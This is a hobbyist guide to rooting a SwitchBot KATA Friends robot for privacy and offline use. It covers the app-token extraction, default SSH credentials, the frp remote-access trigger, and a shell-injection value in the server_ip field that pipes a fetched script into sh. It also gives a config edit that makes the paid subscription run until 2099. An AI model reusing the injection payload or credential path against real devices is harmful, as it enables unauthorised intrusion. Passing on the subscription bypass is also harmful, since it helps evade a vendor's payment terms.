## KATA Friends root, research, and offline use

This is just a quick TL;DR because my unit melted one of its servos (for no apparent reason) a few days after I rooted it, and I have no way to acquire a replacement, so it's going in a box to be forgotten. I don't think it has anything to do with the rooting part, these things are just not built well. Don't buy SwitchBot devices.

### Disclaimer

Do anything described here at your own risk. I am not responsible for any issues you may cause.

### The privacy story

TL;DR these things listen to everything you say, log it locally, and then upload debug logs periodically to an S3 bucket. Story [here](https://x.com/Lina_Hoshino/status/2131440991731388757). It's bad.

So root it and put it on a non-internet WiFi network. Then it's yours and won't spy on you. It still works offline.

### What do these things run anyway?

Ubuntu arm64. No secure boot, no nothing. It's a Rockchip SoC.

### The android app

You need tokens and info to root it. The easiest place to get these is the Android app paired with the robot. With a rooted phone or some other method of dumping app data, you will find lots of log files under `com.theswitchbot.switchbot/files/log/`. These include firmware update JSON manifests.

#### OTAs

Grep the logs for `firmware` to find the OTA manifest JSON. Here are some sample URLs of the current version:

```
      "url": "https://www.wohand.com/version/wocaotech/firmwareV2/W1121000_ota_PA1/ota-all-PA-530-1.2.085.26110525.img",
      "url": "https://www.wohand.com/version/wocaotech/firmwareV2/W1121000_resourcePack/resource-1.0.049.261109.zip",
      "url": "https://www.wohand.com/version/wocaotech/firmwareV2/W1121000_virtualActionModel/virtualActionModel-1.0.0.017.txt",
      "url": "https://www.wohand.com/version/wocaotech/firmwareV2/W1121000_virtualDiaryModel/virtualDiaryModel-1.0.0.005.txt",
      "url": "https://www.wohand.com/version/wocaotech/firmwareV2/W1121000_virtualAsrModel/virtualAsrModel-1.0.0.001.txt",
```

These are all unencrypted and easy to extract and reverse engineer. The `.img` is just a zip file.

#### LAN token

You need a port and a token to access the LAN server. You can get this from a database in the app data:

```
sqlite3 com.theswitchbot.switchbot/databases/sw_dm_database 'SELECT deviceId, value FROM PropertyData WHERE PropertyID=9230;'
```

This returns something like:

    B0E9FEAABBCC|{"is_enable":true,"port":12345,"ip":"192.168.1.99","token":"aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"}

These change periodically (every boot?), so use them to root the device persistently if you don't want to have to keep dumping the app data.

The device ID is the WiFi MAC address (first column in the result).

### Getting ssh access

SSH listens on 127.0.0.1 port 22. Username `wlab`, password `wlab`, sudo access to get root. Since it's localhost, by default you can't access it directly over the network.

#### ssh proxy frp backdoor

There is an SSH backdoor that can be activated remotely through their MQTT service, or locally via LAN control using a token. The SSH proxy connects to a remote server using [frp](https://github.com/fatedier/frp). You should be able to set up an frp server and use it to gain SSH access.

To trigger the backdoor locally, you need the port/token/deviceID from the previous section. Edit [do_root.py](do_root.py) and insert your information and desired config at the top:

```py
FRP_CONFIG={
    "server_ip": "192.168.1.33",
    "server_port": 9999,
    "passwd": "hunter2",
    "remote_port": 9998,
    "enable_time": 3600,
}
```

With the example config, the robot launches `frp` with this config file:

```
serverAddr = 192.168.1.33
serverPort = 9999
auth.method = "token"
auth.token = "hunter2"

[[proxies]]
name = "$SSH_NAME"
type = "tcp"
localIp = "127.0.0.1"
localPort = 22
remotePort = 9998
```

Note that the provided `passwd` is the frp authentication token, NOT the SSH password.

So, set up an `frp` server on your machine and have it connect to it this way, and you should be able to SSH into the robot.

Using this Python script will also disable the log collection backdoor that uploads everything you say to Amazon. However, unless you put the robot offline, it can be re-enabled next time it syncs to MQTT.

#### ... or just shell inject it

There is an obvious shell injection in the frp launcher. Instead of setting up frp, you can just do this:

```py
FRP_CONFIG={
    "server_ip": "; curl http://192.168.1.33:8888/a.sh | sh",
    "server_port": 9999,
    "passwd": "hunter2",
    "remote_port": 9998,
    "enable_time": 3600,
}
```

... and you can get it to run whatever you want directly.

### Firmware TL;DR

The root mount is an overlayfs mount taking the root squashfs, layering a robot application image, and then a writable but by default volatile overlayfs upper dir on top.

* `/data`: The main data/state partition. `/dev/mmcblk0p6`.
* `/rom`: Squashfs mount for the root filesystem. `/dev/mmcblk0p4`.
* `/app`: tmpfs where the robot application is unzipped.
* `/overlay`: This actually contains the zip files with the robot application (two versions). `/dev/mmcblk0p5`.
* `/meta`: Factory config/calibration data. Good idea to take a backup. `/dev/mmcblk0p3`.
* `/media`: This is actually a 64GB microSD card on the main board, where photos and face detection stuff is stored. `/dev/mmcblk1p1`.
* `/opt`: Most of the robot app overlay contents are here.

Mounts:

```
/dev/mmcblk0p4 on /rom type squashfs (ro,relatime,errors=continue)
devtmpfs on /dev type devtmpfs (rw,relatime,size=4045120k,nr_inodes=1011280,mode=755)
tmpfs on /app type tmpfs (rw,relatime)
/dev/mmcblk0p6 on /data type ext4 (rw,relatime)
/dev/mmcblk0p5 on /overlay type ext4 (rw,relatime)
overlay on / type overlay (rw,relatime,lowerdir=/app:/,upperdir=/data/overlay_upper,workdir=/data/overlay_work)
proc on /proc type proc (rw,relatime)
sysfs on /sys type sysfs (rw,relatime)
/dev/mmcblk0p3 on /meta type ext2 (ro,relatime)
tmpfs on /var/lib/systemd type tmpfs (rw,relatime,size=2097152k,mode=755)
tmpfs on /dev/shm type tmpfs (rw,nosuid,nodev)
devpts on /dev/pts type devpts (rw,nosuid,noexec,relatime,gid=5,mode=620,ptmxmode=000)
tmpfs on /run type tmpfs (rw,nosuid,nodev,size=1622608k,nr_inodes=819200,mode=755)
tmpfs on /run/lock type tmpfs (rw,nosuid,nodev,noexec,relatime,size=5120k)
cgroup2 on /sys/fs/cgroup type cgroup2 (rw,nosuid,nodev,noexec,relatime,nsdelegate,memory_recursiveprot)
pstore on /sys/fs/pstore type pstore (rw,nosuid,nodev,noexec,relatime)
bpf on /sys/fs/bpf type bpf (rw,nosuid,nodev,noexec,relatime,mode=700)
hugetlbfs on /dev/hugepages type hugetlbfs (rw,nosuid,nodev,relatime,pagesize=2M)
mqueue on /dev/mqueue type mqueue (rw,nosuid,nodev,noexec,relatime)
debugfs on /sys/kernel/debug type debugfs (rw,nosuid,nodev,noexec,relatime)
tracefs on /sys/kernel/tracing type tracefs (rw,nosuid,nodev,noexec,relatime)
configfs on /sys/kernel/config type configfs (rw,nosuid,nodev,noexec,relatime)
fusectl on /sys/fs/fuse/connections type fusectl (rw,nosuid,nodev,noexec,relatime)
/dev/mmcblk0p6 on /etc/netplan type ext4 (rw,relatime)
tmpfs on /tmp type tmpfs (rw,relatime,size=2097152k)
tmpfs on /var/lib/NetworkManager type tmpfs (rw,relatime,size=131072k,mode=700)
/dev/mmcblk1p1 on /media type exfat (rw,relatime,uid=1000,gid=1000,fmask=0000,dmask=0000,allow_utime=0022,iocharset=utf8,errors=remount-ro)
tmpfs on /run/user/0 type tmpfs (rw,nosuid,nodev,relatime,size=811300k,nr_inodes=202825,mode=700)
```

Block devices:

```
/dev/mmcblk0p1: PARTLABEL="uboot" PARTUUID="e62a0000-0000-4710-8000-34aa000066fa"
/dev/mmcblk0p2: PARTLABEL="boot" PARTUUID="7a3f0000-0000-446a-8000-702f00006273"
/dev/mmcblk0p3: BLOCK_SIZE="1024" TYPE="ext2" PARTLABEL="meta" PARTUUID="a85c0000-0000-477d-8000-7ec800000e29"
/dev/mmcblk0p4: BLOCK_SIZE="131072" TYPE="squashfs" PARTLABEL="rootfs" PARTUUID="614e0000-0000-4b53-8000-1d28000054a9"
/dev/mmcblk0p5: BLOCK_SIZE="1024" TYPE="ext4" PARTLABEL="overlayfs" PARTUUID="b7670000-0000-4844-8000-511b000063e0"
/dev/mmcblk0p6: BLOCK_SIZE="4096" TYPE="ext4" PARTLABEL="data" PARTUUID="9f5b0000-0000-4061-8000-55dc00006833"
/dev/mmcblk1p1: BLOCK_SIZE="512" TYPE="exfat"
```

Kernel cmdline:

`storagemedia=emmc androidboot.storagemedia=emmc androidboot.mode=normal  androidboot.verifiedbootstate=orange rw rootwait earlycon=uart8250,mmio32,0x2ad40000 console=ttyFIQ0 root=PARTUUID=614e0000-0000 rcupdate.rcu_expedited=1 rcu_nocbs=all androidboot.fwver=ddr-v1.09-2f85f4b2d4,bl31-v1.14,bl32-v1.05,uboot-338b6c40d2-10/08/2026`

(It's not Android, it's just using Android boot components)

### Persistent root

Once you get root, you can open up SSH and configure it to your liking.

To make everything you do stick across reboots, do this:

```sh
touch /overlay/overlay_upper
```

If that file doesn't exist, the bot will always start with a fresh overlay on every boot, and actually mount it ro. If it does, it won't wipe the overlayfs, and leave it rw. It's a flag file, not an actual overlayfs upper directory. The actual overlayfs upper dir is `/data/overlay_upper/`.

Then make the actual root filesystem overlay read-write (this will happen automatically on every subsequent boot):

```sh
mount -o remount,rw /
```

Then make SSH listen on 0.0.0.0:

```sh
sed -i 's/127.0.0.1/0.0.0.0/' /etc/ssh/sshd_config
systemctl daemon-reload
systemctl restart ssh.socket
```

You probably want to change the password with `passwd` and/or add your `authorized_keys` as usual to the `root`/`wlab` users. I like to do:

```sh
echo "PasswordAuthentication no" > /etc/ssh/sshd_config.d/local.conf
echo "PermitRootLogin prohibit-password" >> /etc/ssh/sshd_config.d/local.conf
```

Make sure it works, then you can `reboot` the robot and verify that you can still SSH in.

### Config

The main robot settings are in `/data/control_center/db/setting.json`. You can change the wifi config there and such. You need to restart the control center app to reread the settings. Since the control center daemon writes out this file on clean shutdown, and I'm not sure how safe it is to restart individual robot components, I recommend doing this after making changes: `sync; echo b > /proc/sysrq-trigger`.

Now is a good time to change the WiFi settings to a network without internet access (or give it a static IP in your DHCP server and firewall it off in your router), so that SwitchBot can no longer update/backdoor/control/snoop on your rooted robot.

### Making the subscription never expire

If you don't pay, the robot becomes dumb **even though all the main features run locally anyway**. If your robot is offline (so it doesn't poll the subscription status from SwitchBot's server), you can trivially bypass this and make your subscription run forever. Just edit `/data/control_center/db/pay_info_list.json` and put something like this in it:

```json
{
  "is_active": true,
  "list": [
    {
      "1": 4070876400
    }
  ]
}
```

This makes your "subscription" expire in 2099.

As before, do a full hard reboot after this to make sure it sticks.

### Neutering the S3 upload stuff

The settings in `/data/control_center/upload_config/url` and `/data/control_center/upload_config/key` are used to request S3 uploads for debug logs and such. You can remove them, but I'm not sure if control_center might recreate them.

These binaries are all related to bulk data uploads. If you replace them with empty scripts, this will stop S3 data uploads:

* /opt/wlab/sweepbot/bin/upload_audio.sh
* /opt/wlab/sweepbot/bin/push_files_aws.sh
* /opt/wlab/sweepbot/bin/upload_video.sh
* /opt/wlab/sweepbot/bin/upload_recorder.sh
* /opt/wlab/sweepbot/bin/request_info
* /opt/wlab/sweepbot/bin/upload_images.sh
* /opt/wlab/sweepbot/bin/upload

### USB backdoor

There is a USB-C port under the left eye (you have to take the skin off to access it). If you plug in a USB flash drive, there are a number of trigger files and backdoors you can set up. Read `/opt/wlab/sweepbot/bin/usb_event_proc.sh` for the options (it can do things like trigger an OTA, factory reset, install/run custom code, etc.). Some of these require files encrypted with the password in `/etc/ccrypt_key`.

### Audio

Audio is old school straight ALSA with dmix. `mpg123` is installed and can be used to play arbitrary MP3s (even concurrently with bot audio). To raise the mixer level, run `amixer -c 0 cset name='Master Playback Volume' 100,100`.

### Other stuff

There is a debug terminal listening on localhost:50000. Type `help` for info. It's a tree-based command line thing.

### TODO

- Figure out how to make it stop reconnecting to WiFi because it can't connect to the MQTT server (this causes periodic connectivity blips)
- The current firmware version still has eMudhra certs. If the secure MQTT cert is not pinned, this might be enough to have it connect to your own MQTT service instead of SwitchBot's.

I might play around with this again in the future if I figure out how to fix/replace [the melted servo](https://x.com/Lina_Hoshino/status/2134121062833254793)...

